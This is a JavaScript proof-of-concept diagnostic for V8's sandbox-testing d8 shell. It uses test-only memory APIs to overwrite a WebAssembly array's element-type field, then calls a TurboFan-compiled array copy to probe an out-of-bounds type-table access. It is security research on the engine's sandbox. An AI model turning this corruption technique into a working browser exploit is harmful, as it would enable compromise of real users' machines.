// Test-API-only diagnostic to correlate ASan's fault address with V8 objects.
d8.file.execute('pocs/lib/wasm-module-builder.js');
if (typeof Sandbox !== 'object' || typeof Sandbox.corruptObjectField !== 'function')
  throw new Error('requires isolated sandbox-testing d8');
const kTag = 1, kMapOffset = 0, kMapTypeInfoOffset = 0x14,
      kElementTypeOffset = 0x8;
const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
function taggedPtr(o) { return Sandbox.getAddressOf(o) + kTag; }
function get32(a) { return memory.getUint32(a - kTag, true); }
function set32(a,v) { memory.setUint32(a-kTag,v>>>0,true); }
const b = new WasmModuleBuilder();
const $a=b.addArray(kWasmI8,{mutability:true});
b.addFunction('alloc',makeSig([kWasmI32],[wasmRefType($a)]))
 .addBody([kExprLocalGet,0,kGCPrefix,kExprArrayNewDefault,$a]).exportFunc();
b.addFunction('copy_u8',makeSig([wasmRefType($a),kWasmI32,wasmRefType($a),kWasmI32,kWasmI32],[]))
 .addBody([kExprLocalGet,0,kExprLocalGet,1,kExprLocalGet,2,kExprLocalGet,3,kExprLocalGet,4,kGCPrefix,kExprArrayCopy,$a,$a]).exportFunc();
const e=b.instantiate().exports, dst=e.alloc(64), src=e.alloc(64);
const map=get32(taggedPtr(src)+kMapOffset), ti=get32(map+kMapTypeInfoOffset), field=ti+kElementTypeOffset;
const old=get32(field);
print('OBJECT_OFFSETS dst=',Sandbox.getAddressOf(dst),'dst_size=',Sandbox.getSizeOf(dst),
      'src=',Sandbox.getAddressOf(src),'src_size=',Sandbox.getSizeOf(src),
      'map_tagged=',map,'typeinfo_tagged=',ti,
      'field_tagged=',field,'field_untagged_cage_offset=',field-kTag);
print('TYPE_TABLE_OOB_TEST old=',old,'new=0x1fffff00; requesting TurboFan');
%WasmTierUpFunction(e.copy_u8);
set32(field,0x1fffff00);
e.copy_u8(dst,0,src,0,64);
set32(field,old);
print('RETURNED_NORMALLY');